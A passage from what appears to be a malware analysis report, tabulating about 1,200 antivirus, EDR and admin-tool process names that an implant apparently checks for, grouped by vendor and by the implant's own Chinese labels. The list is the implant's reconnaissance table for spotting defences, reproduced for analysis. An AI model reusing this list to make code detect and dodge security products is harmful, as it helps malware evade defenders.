| Tianyan Yunjing | 2 | `titanagent.exe`, `titanmonitor.exe` |
| Topsec | 2 | `topsecmain.exe`, `topsectray.exe` |
| WangFang G01 | 2 | `gov_defence_daemon.exe`, `gov_defence_service.exe` |
| Zhiliang | 2 | `wisevector.exe`, `wisevectorsvc.exe` |
| Beike Cloud Security | 1 | `beikesan.exe` |
| Keniu | 1 | `knsdtray.exe` |
| Lenovo PC Manager | 1 | `lavservice.exe` |
| Micropoint | 1 | `mpmon.exe` |
| Other Chinese / legacy CN-market tools | 20 | `adam.exe`, `ananwidget.exe`, `ast.exe`, `clean.exe`, `cleaner.exe`, `cleaner3.exe`, `cleanpc.exe`, `fyfirewall.exe`, `gg.exe`, `guardgui.exe`, `iparmor.exe`, `iparmor.exe.exe`, `npfmsg.exe`, `parmor.exe`, `pfw.exe`, `sphinx.exe`, `supporter5.exe`, `trojanhunter.exe`, `usbkiller.exe`, `webscanx.exe` |

#### International AV / EDR vendors

| Vendor | # | Process names (sample) |
|---|---|---|
| Symantec / Norton | 53 | `advchk.exe`, `aupdate.exe`, `bootwarn.exe`, `ccapp.exe`, `ccevtmgr.exe`, `ccpxysvc.exe`, `ccregvfy.exe`, `ccsetmgr.exe` … (+45) |
| McAfee / Trellix | 52 | `alogserv.exe`, `avconsol.exe`, `cmgrdian.exe`, `cpd.exe`, `engineserver.exe`, `fcag.exe`, `fcagate.exe`, `fcags.exe` … (+44) |
| Kaspersky | 23 | `_avp32.exe`, `_avpcc.exe`, `_avpm.exe`, `avp.exe`, `avpcc.exe`, `avpdos32.exe`, `avpm.exe`, `avptc32.exe` … (+15) |
| Sophos | 23 | `alsvc.exe`, `mcsagent.exe`, `mcsclient.exe`, `savadminservice.exe`, `savmain.exe`, `savprogress.exe`, `savscan.exe`, `sdcservice.exe` … (+15) |
| F-Secure | 21 | `f-secure.exe`, `fameh32.exe`, `fch32.exe`, `fih32.exe`, `findviru.exe`, `fnrb32.exe`, `fsaa.exe`, `fsav.exe` … (+13) |
| AVG | 20 | `aavgapi.exe`, `avg.exe`, `avgam.exe`, `avgaurd.exe`, `avgcc.exe`, `avgchsvx.exe`, `avgcsrvx`, `avgemc.exe` … (+12) |
| Trend Micro | 19 | `coreframeworkhost.exe`, `coreserviceshell.exe`, `ntrtscan.exe`, `ofcpfwsvc.exe`, `patch.exe`, `pccguide.exe`, `pcciomon.exe`, `pccntmon.exe` … (+11) |
| Avast (incl. Norton 25) | 18 | `afwserv.exe`, `ashdisp.exe`, `ashmaisv.exe`, `ashserv.exe`, `ashsimpl.exe`, `ashwebsv.exe`, `aswengsrv.exe`, `aswidsagent.exe` … (+10) |
| Panda Security | 16 | `apvxdwin.exe`, `avciman.exe`, `avengine.exe`, `avltmain.exe`, `iface.exe`, `pavfires.exe`, `pavfnsvr.exe`, `pavkre.exe` … (+8) |
| Microsoft Defender / MSE | 13 | `drwatson.exe`, `emet_agent.exe`, `emet_service.exe`, `mpcmdrun.exe`, `msascui.exe`, `msascuil.exe`, `msmpeng.exe`, `msseces.exe` … (+5) |
| Avira | 11 | `atguard.exe`, `avcenter.exe`, `avesvc.exe`, `avgnt.exe`, `avguard.exe`, `avira.exe`, `avnt.exe`, `avsched32.exe` … (+3) |
| CA eTrust / Total Defense | 11 | `amrt.exe`, `ezantivirusregistrationcheck.exe`, `inocit.exe`, `inorpc.exe`, `inort.exe`, `inotask.exe`, `inouptng.exe`, `isafe.exe` … (+3) |
| Dr.Web | 11 | `cureit.exe`, `drwadins.exe`, `drweb.exe`, `drweb32w.exe`, `drwebcom.exe`, `drwebscd.exe`, `dwengine.exes`, `spidercpl.exe` … (+3) |
| Lavasoft / Ad-Aware | 10 | `aawtray.exe`, `ad-aware.exe`, `ad-watch.exe`, `adaware.exe`, `adawarebp.exe`, `adawareservice.exe`, `adawaretray.exe`, `lavasofttcpservice.exe` … (+2) |
| Bitdefender | 9 | `bdagent.exe`, `bdredline.exe`, `bdservicehost.exe`, `bdswitch.exe`, `bitdefender.exe`, `bitdefendercom.exe`, `secenter.exe`, `vsserv.exe` … (+1) |
| Fortinet | 9 | `fctsecsvr.exe`, `forticlient.exe`, `fortiesnac.exe`, `fortiproxy.exe`, `fortiscand.exe`, `fortisslvpndaemon.exe`, `fortitcs.exe`, `fortitray.exe` … (+1) |
| G Data | 8 | `avk.exe`, `avkbackupservice.exe`, `avkcl.exe`, `avkpop.exe`, `avkproxy.exe`, `avkwctl.exe`, `avkwctl9.exe`, `gdscan.exe` |
| Cynet | 7 | `cynetar.exe`, `cynetds.exe`, `cyneteps.exe`, `cynetgw.exe`, `cynetlauncher.exe`, `cynetms.exe`, `cynetsd64.exe` |
| F-Prot | 7 | `f-agnt95.exe`, `f-prot.exe`, `f-prot95.exe`, `f-stopw.exe`, `fp-win.exe`, `fpavserver.exe`, `fprottray.exe` |
| SentinelOne | 7 | `sentinelagent.exe`, `sentinelagentworker.exe`, `sentinelmemoryscanner.exe`, `sentinelservicehost.exe`, `sentinelstaticengine.exe`, `sentinelstaticenginescanner.exe`, `sentinelui.exe` |
| CMC | 6 | `cmccore.exe`, `cmcepagent.exe`, `cmcfmon.exe`, `cmclog.exe`, `cmcnecore.exe`, `cmctrayicon.exe` |
| Comodo | 5 | `cavwp.exe`, `ccavsrv.exe`, `cfp.exe`, `cmdvirth.exe`, `cpf.exe` |
| ESET | 5 | `ecls.exe`, `egui.exe`, `eguiproxy.exe`, `ekrn.exe`, `eshasrv.exe` |
| Max Secure | 5 | `liveupdatesd.exe`, `maxavplusdm.exe`, `maxrcsystemtray.exe`, `rcsystemtray.exe`, `sdsystemtray.exe` |
| Agnitum Outpost | 4 | `acs.exe`, `op_mon.exe`, `outpost.exe`, `outpostinstall.exe` |
| ClamAV / ClamWin | 4 | `clamscan.exe`, `clamtray.exe`, `clamwin.exe`, `freshclam.exe` |
| Elastic Security | 4 | `agentbeat.exe`, `elastic-agent.exe`, `elastic-endpoint.exe`, `winlogbeat.exe` |
| Emsisoft (a-squared) | 4 | `a2cmd.exe`, `a2free.exe`, `a2guard.exe`, `a2service.exe` |
| Ikarus | 4 | `guardnt.exe`, `guardxkickoff.exe`, `guardxservice.exe`, `pestpatrol.exe` |
| Illumio ZTS | 4 | `venagentmgr.exe`, `venagentmonitor.exe`, `venplatformhandler.exe`, `venvtapserver.exe` |
| PSafe | 4 | `psafecategoryfinder.exe`, `psafesvc.exe`, `psafesystray.exe`, `safeweb.exe` |
| Cybereason | 3 | `cybereasonav.exe`, `cybereasonransomfree.exe`, `cybereasonransomfreeservicehost.exe` |
| K7 Computing | 3 | `k7tsecurity.exe`, `k7tsmain.exe`, `k7tsupdt.exe` |
| Malwarebytes | 3 | `mbam.exe`, `mbamservice.exe`, `mbamtray.exe` |
| AhnLab V3 | 2 | `patray.exe`, `v3svc.exe` |
| CrowdStrike Falcon | 2 | `csfalconcontainer.exe`, `csfalconservice.exe` |
| FireEye | 2 | `xagt.exe`, `xagtnotif.exe` |
| Cylance | 1 | `cylancesvc.exe` |
| Endgame | 1 | `endgame.exe` |
| Palo Alto Networks | 1 | `paninstaller.exe` |

#### Entries that are not security products

Some labels are not about security products at all, they detect offensive tools. Probably to let the operator know if the machine already runs a scanner, a brute-forcer or a miner, maybe from another attacker.

| Label (translated) | Process names |
|---|---|
| `发现S-U`: "Serv-U found" | `servudaemon.exe` |
| `在扫1433`: "Scanning 1433" (MSSQL scanner running) | `1433.exe` |
| `在爆破`: "Brute-forcing" | `dub.exe` |
| `流量矿石`: "Traffic miner" | `miner.exe` |
| Admin / misc. software (zabbix agent, Sysinternals, `sfc`, Ethereal…) | `arr.exe`, `au.exe`, `avserver.exe`, `cdp.exe`, `cfd.exe`, `defenderdaemon.exe`, `dssagent.exe`, `emsw.exe`, `ethereal.exe`, `fpwin.exe`, `htpatch.exe`, `processmonitor.exe`, `sfc.exe`, `sh.exe`, `showbehind.exe`, `tc.exe`, `titanin.exe`, `zabbix_agentd` |

<details>
<summary>Full list: 1,206 process names grouped by the implant's own labels (click to expand)</summary>

<pre>
已知杀软进程,名称暂未收录 [451]: ackwin32.exe, advxdwin.exe, agentsvr.exe, agentw.exe, akrnl.exe, alertsvc.exe, alevir.exe, amon9x.exe, antivir.exe, antivirus.exe, ants.exe, apimonitor.exe, aplica32.exe, armor2net.exe, ash.exeexe.exe, ashenhcd.exe, ashpopwz.exe, ashskpck.exe, atcon.exe, atro55en.exe, atupdater.exe, auto-protect.nav80try.exe, autotrace.exe, autoupdate.exe, ave32.exe, aveval.exe, avevl32.exe, avgcc32.exe, avgcsrvx.exe, avgctrl.exe, avkserv.exe, avkservice.exe, avp32.exe, avsynmgr.exe, avwin95.exe, avwinnt.exe, avwupd.exe, avwupd32.exe, avxmonitor.exe, avxmonitor9x.exe, avxmonitornt.exe, avxquar.exe, backweb.exe, bd_professional.exe, belt.exe, bidef.exe, bidserver.exe, bipcp.exe, bipcpevalsetup.exe, bisp.exe, blackice.exe, bootconf.exe, borg2.exe, bs120.exe, bundle.exe, bvt.exe, cafix.exe, cfiadmin.exe, cfiaudit.exe, cfinet.exe, cfinet32.exe, cfpconfig.exe, claw95.exe, claw95cf.exe, cleanup.exe, click.exe, cmdagent.exe, cmesys.exe, cmon016.exe, connectionmonitor.exe, cpf9x206.exe, cpfnt206.exe, ctrl.exe, cwnb181.exe, cwntdwmo.exe, datemanager.exe, dcomx.exe, defwatch.exe, deputy.exe, divx.exe, dllcache.exe, dllreg.exe, doors.exe, dpf.exe, dpfsetup.exe, drvirus.exe, drweb32.exe, drwebupw.exe, dvp95.exe, dvp95_0.exe, dwebio.exe, dwebllio.exe, ecengine.exe, efpeadm.exe, ent.exe, esafe.exe, escanh95.exe, escanhnt.exe, escanv95.exe, espwatch.exe, etrustcipe.exe, evpn.exe, exantivirus-cnet.exe, exe.avxw.exe, expert.exe, explore.exe, f-sched.exe, filemon.exe, firewall.exe, fortiscan.exe, fp-win_trial.exe, fprot.exe, frminst.exe, frw.exe, fsgk32.exe, fsguiexe.exe, fspex.exe, gator.exe, gbmenu.exe, gbpoll.exe, gcasdtserv.exe, gcasserv.exe, generics.exe, giantantispyware.exe, gmt.exe, hacktracersetup.exe, hbinst.exe, hbsrv.exe, hotactio.exe, hotpatch.exe, hregmon.exe, hrres.exe, hsockpe.exe, htlog.exe, hupdate.exe, hwpe.exe, hxdl.exe, hxiul.exe, iamserv.exe, ibmasn.exe, ibmavsp.exe, icload95.exe, icloadnt.exe, icmon.exe, icssuppnt.exe, icsupp95.exe, icsuppnt.exe, idle.exe, iedll.exe, ifw2000.exe, inetlnfo.exe, inetupd.exe, init.exe, intren.exe, iomon98.exe, isatray.exe, istsvc.exe, jammer.exe, jdbgmrg.exe, jedi.exe, kavlite40eng.exe, kavpers40eng.exe, kerio-pf-213-en-win.exe, kerio-wrl-421-en-win.exe, kerio-wrp-421-en-win.exe, kernel32.exe, killprocesssetup161.exe, ldnetmon.exe, ldpro.exe, ldpromenu.exe, lnetinfo.exe, loader.exe, localnet.exe, lockdown.exe, lockdown2000.exe, lookout.exe, lordpe.exe, luinit.exe, luspt.exe, mamutu.exe, mapisvc32.exe, mcagent.exe, mcregwiz.exe, mcscript.exe, mcscript_inuse.exe, mctool.exe, mcupdate.exe, mgavrtcl.exe, mgavrte.exe, minilog.exe, monitor.exe, moolive.exe, mrflux.exe, msapp.exe, msbb.exe, msblast.exe, msccn32.exe, msconfig.exe, msdm.exe, msdos.exe, msiexec16.exe, msinfo32.exe, mslaugh.exe, msmsgri32.exe, mssmmc32.exe, mssys.exe, mu0311ad.exe, mwatch.exe, myagtsvc.exe, myagttry.exe, n32scanw.exe, navap.exe, navap.navapsvc.exe, navdx.exe, navnt.exe, navstub.exe, navw32.exe, navwnt.exe, nc2000.exe, ncinst4.exe, neomonitor.exe, netarmor.exe, netd32.exe, netinfo.exe, netmon.exe, netscanpro.exe, netspyhunter-1.2.exe, netstat.exe, netutils.exe, nisserv.exe, nod32.exe, normist.exe, norton_internet_secu_3.0_407.exe, notstart.exe, npavtray.exe, npf40_tw_98_nt_me_2k.exe, npfmessenger.exe, nsched32.exe, nssserv.exe, nsstray.exe, nssys32.exe, nstask32.exe, nsupdate.exe, nt.exe, ntos.exe, ntvdm.exe, ntxconfig.exe, nui.exe, nupgrade.exe, nvarch16.exe, nvc95.exe, nvcod.exe, nvcte.exe, nvcut.exe, nvsvc32.exe, nwinst4.exe, nwservice.exe, nwtool16.exe, ollydbg.exe, onsrvr.exe, opssvc.exe, optimize.exe, ostronet.exe, otfix.exe, outpostproinstall.exe, padmin.exe, panixk.exe, pavcl.exe, pavw.exe, pccwin98.exe, pcfwallicon.exe, pcip10117_0.exe, pdsetup.exe, periscope.exe, perswf.exe, pertsk.exe, pervac.exe, pf2.exe, pfwadmin.exe, pingscan.exe, platin.exe, pnmsrv.exe, popscan.exe, portdetective.exe, portmonitor.exe, ppinupdt.exe, pptbc.exe, ppvstop.exe, prevx.exe, procdump.exe, procexplorerv1.0.exe, programauditor.exe, proport.exe, psimsvc.exe, pspf.exe, purge.exe, qhonline.exe, qhonsvc.exe, qhset.exe, qhwscsvc.exe, rav7.exe, rav7win.exe, rav8win32eng.exe, ray.exe, reged.exe, regedit.exe, regedt32.exe, rescue.exe, rrguard.exe, rshell.exe, rulaunch.exe, rundll.exe, rundll16.exe, ruxdll32.exe, sahagent.exe, sality.exe, save.exe, savenow.exe, sc.exe, scam32.exe, scan32.exe, scan95.exe, scanningprocess.exe, scanpm.exe, sdra64.exe, serv95.exe, setup_flowprotector_us.exe, setupvameeval.exe, sgssfw32.exe, shellspyinstall.exe, shn.exe, sitecli.exe, sms.exe, smss32.exe, sofi.exe, sperm.exe, spf.exe, spoler.exe, spoolcv.exe, spoolsv32.exe, spyxx.exe, srexe.exe, srng.exe, ss3edit.exe, ssg_4104.exe, ssgrate.exe, st2.exe, start.exe, stcloader.exe, stopsignav.exe, supftrl.exe, support.exe, svchostc.exe, svchosts.exe, sweep95.exe, sweepnet.sweepsrv.sys.swnetsup.exe, sysedit.exe, sysupd.exe, taskmg.exe, taskmo.exe, taumon.exe, tca.exe, tcm.exe, tds-3.exe, tds2-98.exe, tds2-nt.exe, teekids.exe, tfak.exe, tfak5.exe, tgbob.exe, titaninxp.exe, tracert.exe, trickler.exe, trjsetup.exe, trojan.exe, trojantrap3.exe, tsadbot.exe, undoboot.exe, updat.exe, update.exe, upgrad.exe, utpost.exe, vba32ecm.exe, vba32ifs.exe, vba32ldr.exe, vba32pp3.exe, vbcons.exe, vbsntw.exe, vbust.exe, vbwin9x.exe, vbwinntw.exe, vcsetup.exe, vet32.exe, vet95.exe, vfsetup.exe, vir-help.exe, virusmdpersonalfirewall.exe, vnlan300.exe, vnpc3000.exe, vpfw30s.exe, vrfwsvc.exe, vrrw32.exe, vscan40.exe, vscenu6.02d30.exe, vsched.exe, vsecomr.exe, vsisetup.exe, vsmain.exe, vswin9xe.exe, vswinntse.exe, vswinperse.exe, w32dsm89.exe, w9x.exe, watchdog.exe, webdav.exe, wfindv32.exe, whoswatchingme.exe, wimmun32.exe, win-bugsfix.exe, win32.exe, win32us.exe, winactive.exe, window.exe, windows.exe, wininetd.exe, wininitx.exe, winlogin.exe, winmain.exe, winnet.exe, winppr32.exe, winrecon.exe, winservn.exe, winssk32.exe, winssnotify.exe, winstart.exe, winstart001.exe, wintsk32.exe, winupdate.exe, wkufind.exe, wnad.exe, wnt.exe, wradmin.exe, wsbgate.exe, wupdater.exe, wupdt.exe, wyvernworksfirewall.exe, xpf202en.exe, zapsetup3001.exe, zatutor.exe, zlclient.exe, zonalm2601.exe
McAfee(迈克菲-可能为Trellix) [45]: avconsol.exe, cmgrdian.exe, cpd.exe, engineserver.exe, fcag.exe, fcagate.exe, fcags.exe, fcagswd.exe, firesvc.exe, firetray.exe, frameworkservice.exe, guarddog.exe, hipsvc.exe, macompatsvc.exe, masvc.exe, mcafeefire.exe, mcamnsvc.exe, mcmnhdlr.exe, mcshield.exe, mctary.exe, mctray.exe, mcvsrte.exe, mcvsshld.exe, mfeann.exe, mfecanary.exe, mfeconsole.exe, mfeesp.exe, mfefire.exe, mfefw.exe, mfemms.exe, mfetp.exe, mfevtps.exe, mfewc.exe, mfewch.exe, mghtml.exe, mpfagent.exe, mpfservice.exe, mpftray.exe, naprdmgr.exe, shstat.exe, tbmon.exe, udaterui.exe, vshwin32.exe, vsstat.exe, vstskmgr.exe
AVG [20]: aavgapi.exe, avg.exe, avgam.exe, avgaurd.exe, avgcc.exe, avgchsvx.exe, avgcsrvx, avgemc.exe, avgfwsrv.exe, avgnsx.exe, avgntmgr.exe, avgrsx.exe, avgserv.exe, avgserv9.exe, avgsvc.exe, avgtray.exe, avgui.exe, avgupsvc.exe, avgw.exe, avgwdsvc.exe
F-Secure [20]: f-secure.exe, fameh32.exe, fch32.exe, fih32.exe, findviru.exe, fnrb32.exe, fsaa.exe, fsav.exe, fsav32.exe, fsav530stbyb.exe, fsav530wtbyb.exe, fsav95.exe, fsavgui.exe, fsdfwd.exe, fsgk32st.exe, fsm32.exe, fsma32.exe, fsmb32.exe, fsorsp64.exe, fssm32.exe
Symantec(赛门铁克) [15]: ccapp.exe, ccpxysvc.exe, ccsetmgr.exe, cfgwiz.exe, lsetup.exe, luall.exe, lucomserver.exe, sbserv.exe, sepwscsvc64.exe, smc.exe, smcgui.exe, snac.exe, symproxysvc.exe, vpc32.exe, vptray.exe
熊猫卫士 [13]: apvxdwin.exe, avciman.exe, avengine.exe, pavfires.exe, pavfnsvr.exe, pavkre.exe, pavprot.exe, pavproxy.exe, pavprsrv.exe, pavsrv51.exe, pavss.exe, prevsrv.exe, remupd.exe
金山毒霸 [13]: kislive.exe, kmailmon.exe, knewvip.exe, ksafesvc.exe, ksafetray.exe, kscan.exe, kupdata.exe, kwatch.exe, kwsprotect64.exe, kxecenter.exe, kxemain.exe, kxescore.exe, kxetray.exe
Norton(赛门铁克) [12]: ccregvfy.exe, ccsvchst.exe, iamapp.exe, nav.exe, navapsvc.exe, navapw32.exe, nisum.exe, nmain.exe, nortonsecurity.exe, npfmntor.exe, nprotect.exe, rtvscan.exe
Sophos AV [10]: savprogress.exe, sophos ui.exe, sophoscleanm.exe, sophosfilescanner.exe, sophosfs.exe, sophoshealth.exe, sophosntpservice.exe, sophososquery.exe, sophossafestore64.exe, sophosui.exe
Symantec [10]: aupdate.exe, bootwarn.exe, defalert.exe, defscangui.exe, iamstats.exe, luau.exe, spbbcsvc.exe, symlcsvc.exe, symtray.exe, vpc42.exe
Fortinet(飞塔) [9]: fctsecsvr.exe, forticlient.exe, fortiesnac.exe, fortiproxy.exe, fortiscand.exe, fortisslvpndaemon.exe, fortitcs.exe, fortitray.exe, fortiwf.exe
Avast [8]: ashdisp.exe, ashwebsv.exe, aswscan.exe, aswupdsv.exe, avastbrowser.exe, avastsvc.exe, avastui.exe, beagle.exe
BitDefender [8]: bdagent.exe, bdredline.exe, bdservicehost.exe, bitdefender.exe, bitdefendercom.exe, secenter.exe, vsserv.exe, xcommsvr.exe
Kaspersky(卡巴斯基) [8]: avp.exe, avpcc.exe, avpm.exe, kaspersky.exe, kavfs.exe, kavfswp.exe, kavtray.exe, klnagent.exe
Cynet [7]: cynetar.exe, cynetds.exe, cyneteps.exe, cynetgw.exe, cynetlauncher.exe, cynetms.exe, cynetsd64.exe
Kaspersky [7]: kav.exe, kavmm.exe, kavpf.exe, kavpfw.exe, kavstart.exe, kavsvc.exe, kavsvcui.exe
Lavasoft [7]: aawtray.exe, ad-watch.exe, adawarebp.exe, adawaretray.exe, lavasofttcpservice.exe, webcompanion.exe, webcompanioninstaller.exe
NANO-Antivirus [7]: nanoav.exe, nanoav64.exe, nanoreport.exe, nanoreportc.exe, nanoreportc64.exe, nanorst.exe, nanosvc.exe
Norton V25(Avast) [7]: afwserv.exe, aswengsrv.exe, aswidsagent.exe, avdump.exe, nlltoolssvc.exe, nortonsvc.exe, wsc_proxy.exe
SentinelOne(哨兵一号) [7]: sentinelagent.exe, sentinelagentworker.exe, sentinelmemoryscanner.exe, sentinelservicehost.exe, sentinelstaticengine.exe, sentinelstaticenginescanner.exe, sentinelui.exe
eTrust [7]: inocit.exe, inorpc.exe, inort.exe, inotask.exe, inouptng.exe, isafe.exe, vettray.exe
火绒安全 [7]: hipsdaemon.exe, hipslog.exe, hipsmain.exe, hipstray.exe, usysdiag.exe, wsctrl.exe, wsctrlsvc.exe
SafeDog(安全狗) [6]: cloudhelper.exe, safedog.exe, safedogserverui.exe, safedogsiteapache.exe, safedogsiteiis.exe, safedogtray.exe
Trellix EDR(McAfee &amp;&amp; 火眼) [6]: macmnsvc.exe, mfeatp.exe, mfeensppl.exe, mfehcs.exe, mfemactl.exe, updaterui.exe
护卫神 [6]: hws.exe, hws_ui.exe, hwsd.exe, hwshostmaster.exe, hwshostpanel.exe, hwspanel.exe
趋势科技 [6]: patch.exe, pccpfw.exe, pcctlcom.exe, pcscan.exe, tmntsrv.exe, tmproxy.exe
Arcabit [5]: arcadc.exe, arcamainsv.exe, arcatasksservice.exe, arcavir.exe, arcavirmaster.exe
CMC Endpoint Security [5]: cmccore.exe, cmcepagent.exe, cmcfmon.exe, cmclog.exe, cmcnecore.exe
Dr.Web [5]: drwadins.exe, drweb.exe, spidercpl.exe, spiderml.exe, spiderui.exe
DrWeb [5]: drweb32w.exe, drwebcom.exe, drwebscd.exe, dwengine.exes, spidernt.exe
F-Prot [5]: f-agnt95.exe, f-prot.exe, f-prot95.exe, f-stopw.exe, fpavserver.exe
Microsoft Security Essentials [5]: drwatson.exe, msmpeng.exe, msseces.exe, mssense.exe, nissrv.exe
Trend Micro(趋势科技) [5]: coreframeworkhost.exe, coreserviceshell.exe, tmlisten.exe, tmpfw.exe, uiwatchdog.exe
TrendMicro [5]: ntrtscan.exe, pccntmon.exe, pop3trap.exe, tmbmsrv.exe, webtrap.exe
腾讯云安全 [5]: baradagent.exe, sgagent.exe, ydedr.exe, ydlive.exe, ydservice.exe
360TotalSecurity(360国际版) [4]: qhactivedefense.exe, qhsafemain.exe, qhsafetray.exe, qhwatchdog.exe
ALYac [4]: ayagent.exe, aylaunch.exe, ayrtsrv.exe, ayupdate2.exe
Avira(小红伞) [4]: avcenter.exe, avgnt.exe, avguard.exe, sched.exe
Bkav [4]: bka.exe, bkavservice.exe, bkavutil.exe, blupro.exe
CAT-QuickHeal [4]: onlinent.exe, quhlpsvc.exe, sapissvc.exe, scanwscs.exe
Comodo [4]: cavwp.exe, ccavsrv.exe, cmdvirth.exe, cpf.exe
ESET NOD32 [4]: egui.exe, eguiproxy.exe, ekrn.exe, eshasrv.exe
Elastic Security [4]: agentbeat.exe, elastic-agent.exe, elastic-endpoint.exe, winlogbeat.exe
IObit Malware Fighter [4]: imf.exe, imfcore.exe, imfsrv.exe, imfsrvwsc.exe
Illumio ZTS [4]: venagentmgr.exe, venagentmonitor.exe, venplatformhandler.exe, venvtapserver.exe
Norton [4]: navlu32.exe, npscheck.exe, npssvc.exe, nsmdtr.exe
SUPERAntiSpyware [4]: sabsvc.exe, sadblock.exe, sascore.exe, superantispyware.exe
Trapmine [4]: trapminedeployer.exe, trapmineenterpriseconfig.exe, trapmineenterpriseservice.exe, trapmineupgradeservice.exe
windows流氓软件清理大师 [4]: clean.exe, cleaner.exe, cleaner3.exe, cleanpc.exe
启明星辰天珣EDRAgent [4]: esav.exe, escc.exe, escccontrol.exe, esccindex.exe
奇安信天擎 [4]: qaxengmanager.exe, tqclient.exe, tqdefender.exe, tqtray.exe
戎码翼龙 NG-EDR [4]: rm_hips.exe, rm_live.exe, rm_service.exe, rm_tray.exe
阿里系监控 [4]: alidetect, alihips, alinet, aliscriptengine
360主机卫士Web [3]: 360websafe.exe, qhsrv.exe, qhwebshellguard.exe
360杀毒 [3]: 360rp.exe, 360sd.exe, scrscan.exe
Ad-Aware [3]: ad-aware.exe, adaware.exe, adawareservice.exe
Cybereason [3]: cybereasonav.exe, cybereasonransomfree.exe, cybereasonransomfreeservicehost.exe
Cyren [3]: vseamps.exe, vsedsps.exe, vseqrts.exe
Ikarus [3]: guardxkickoff.exe, guardxservice.exe, pestpatrol.exe
Jiangmin [3]: kvfw.exe, kvsrvxp.exe, kvwsc.exe
K7AntiVirus [3]: k7tsecurity.exe, k7tsmain.exe, k7tsupdt.exe
Kaspersky AntiVirus [3]: avpdos32.exe, avptc32.exe, avpupd.exe
Malwarebytes [3]: mbam.exe, mbamservice.exe, mbamtray.exe
Max Secure Software [3]: maxrcsystemtray.exe, rcsystemtray.exe, sdsystemtray.exe
MyFreeInternetUpdate [3]: mfin32.exe, mfw2en.exe, mfweng3.02d30.exe
OneSec(微步) [3]: tbagent.exe, tbagentsrv.exe, tbguard.exe
PSafe [3]: psafecategoryfinder.exe, psafesvc.exe, psafesystray.exe
Qihoo-360 [3]: 360rps.exe, 360skylarsvc.exe, liveupdate360.exe
SecureAge APEX [3]: clamd.exe, everythingserver.exe, universalavservice.exe
Sysmantec [3]: symsport.exe, symwsc.exe, synmgr.exe
TotalDefense [3]: amrt.exe, prd.managementconsole.exe, swatchersrv.exe
VIPRE [3]: sbamsvc.exe, sbamtray.exe, vipreedgeprotection.exe
ViRobot [3]: vrmonnt.exe, vrmonsvc.exe, vrproxyd.exe
Webroot [3]: npwebroot.exe, spysweeperui.exe, wrsa.exe
Windows Defender Antivirus [3]: mpcmdrun.exe, msascui.exe, securityhealthservice.exe
Yandex [3]: yandesk.exe, yandex.exe, yandexdisk.exe
Zillya [3]: zavaux.exe, zavcore.exe, zillya.exe
ZoneAlarm [3]: vsmon.exe, zapro.exe, zonealarm.exe
eGambit [3]: dasc.exe, dastray.exe, memscan64.exe
eScan [3]: avpmapp.exe, consctl.exe, mwaser.exe
nProtect [3]: npkcmsvc.exe, npnj5agent.exe, nspupsvc.exe
亚信DS客户端 [3]: dsa.exe, dsvp.exe, uniaccessagent.exe
卡巴斯基 [3]: _avp32.exe, _avpcc.exe, _avpm.exe
微软杀毒 [3]: emet_agent.exe, emet_service.exe, mssecess.exe
木马克星 [3]: iparmor.exe, iparmor.exe.exe, parmor.exe
深信服EDRAgent [3]: edr_agent.exe, edr_monitor.exe, edr_sec_plan.exe
腾讯电脑管家 [3]: qqpcnetflow.exe, qqpcrealtimespeedup.exe, qqpctray.exe
阿里云盾 [3]: aliyun_assist_service.exe, aliyundun.exe, aliyundunupdate.exe
360保险箱 [2]: 360safebox.exe, safeboxtray.exe
Acronis [2]: acronis_license_service.exe, arsm.exe
Agnitum outpost (Outpost防火墙) [2]: acs.exe, outpost.exe
ClamWin [2]: clamscan.exe, clamtray.exe
CrowdStrike Falcon(猎鹰) [2]: csfalconcontainer.exe, csfalconservice.exe
D盾 [2]: d_manage.exe, d_safe_manage.exe
FireEye(火眼) [2]: xagt.exe, xagtnotif.exe
G Data文件系统实时监控 [2]: avkwctl.exe, avkwctl9.exe
H+BEDV [2]: avsched32.exe, avwupsrv.exe
H+BEDV Datentechnik GmbH [2]: avnt.exe, avwin.exe
IBM ISS Proventia [2]: blackd.exe, rapapp.exe
Kerio Personal Firewall [2]: persfw.exe, wrctrl.exe
MaxSecure [2]: liveupdatesd.exe, maxavplusdm.exe
Mongoosa [2]: mongoosagui.exe, mongoose.exe
NeoWatch [2]: neowatchlog.exe, neowatchtray.exe
PC Tools AntiVirus [2]: pctav.exe, pctsgui.exe
PC-cillin [2]: pccguide.exe, pcciomon.exe
Rising(瑞星杀毒) [2]: ravmon.exe, ravmond.exe
SAV [2]: savadminservice.exe, savscan.exe
Shield Antivirus [2]: cksoftshiedantivirus4.exe, shieldtray.exe
SonicWALL [2]: swagent.exe, swdoctor.exe
Spyware Terminator [2]: spywareterminator.exe, spywareterminatorshield.exe
Total Velocity [2]: tvmd.exe, tvtmd.exe
UnThreat [2]: unthreat.exe, utsvc.exe
VIRUSfighter [2]: avwatchservice.exe, vfprotray.exe
a-squared free [2]: a2free.exe, a2service.exe
eEye Digital Security [2]: blink.exe, eeyeevnt.exe
云锁 [2]: yunsuo_agent_daemon.exe, yunsuo_agent_service.exe
亚信安全防毒墙网络版 [2]: pccnt.exe, pccntupd.exe
天擎 [2]: qaxentclient.exe, qaxtray.exe
天眼云镜 [2]: titanagent.exe, titanmonitor.exe
天融信终端防御 [2]: topsecmain.exe, topsectray.exe
安全狗 [2]: safedogguardcenter.exe, safedogupdatecenter.exe
安天智甲 [2]: amediummanager.exe, kismain.exe
安天防线 [2]: agb.exe, ahprocmonserver.exe
安恒主机卫士 [2]: agentservice.exe, protectmain.exe
智量安全 [2]: wisevector.exe, wisevectorsvc.exe
百度卫士 [2]: baidusafetray.exe, bddownloader.exe
百度杀毒 [2]: baidusd.exe, baidusdsvc.exe
网防G01 [2]: gov_defence_daemon.exe, gov_defence_service.exe
蓝鲸Agent [2]: gse_win_agent.exe, gse_win_daemon.exe
360(奇安信)天擎 [1]: 360entmisc.exe
360保险箱保护程序 [1]: safeboxtray
360安全卫士-主动防御 [1]: zhudongfangyu.exe
360安全卫士-主程序 [1]: 360safe.exe
360安全卫士-实时保护 [1]: 360tray.exe
360杀毒-网盾 [1]: wdswfsafe.exe
AVAST!VirusCleaner [1]: ashsimpl.exe
AVZ [1]: avz.exe
Adtomi [1]: prmvr.exe
AirDefense [1]: airdefense.exe
Alset Inc [1]: emsw.exe
Alwil [1]: ashmaisv.exe
Anti-Trojan Elite [1]: anti-trojan.exe
Anti-Virus [1]: tnbutil.exe
AntiVir [1]: atguard.exe
AntiVirus AutoUpdater [1]: autodown.exe
Application Request Route [1]: arr.exe
Avast Anti-virus [1]: ashserv.exe
Avira AntiVir Security Service [1]: avesvc.exe
BitDefender Module [1]: bdswitch.exe
Broderbund [1]: dssagent.exe
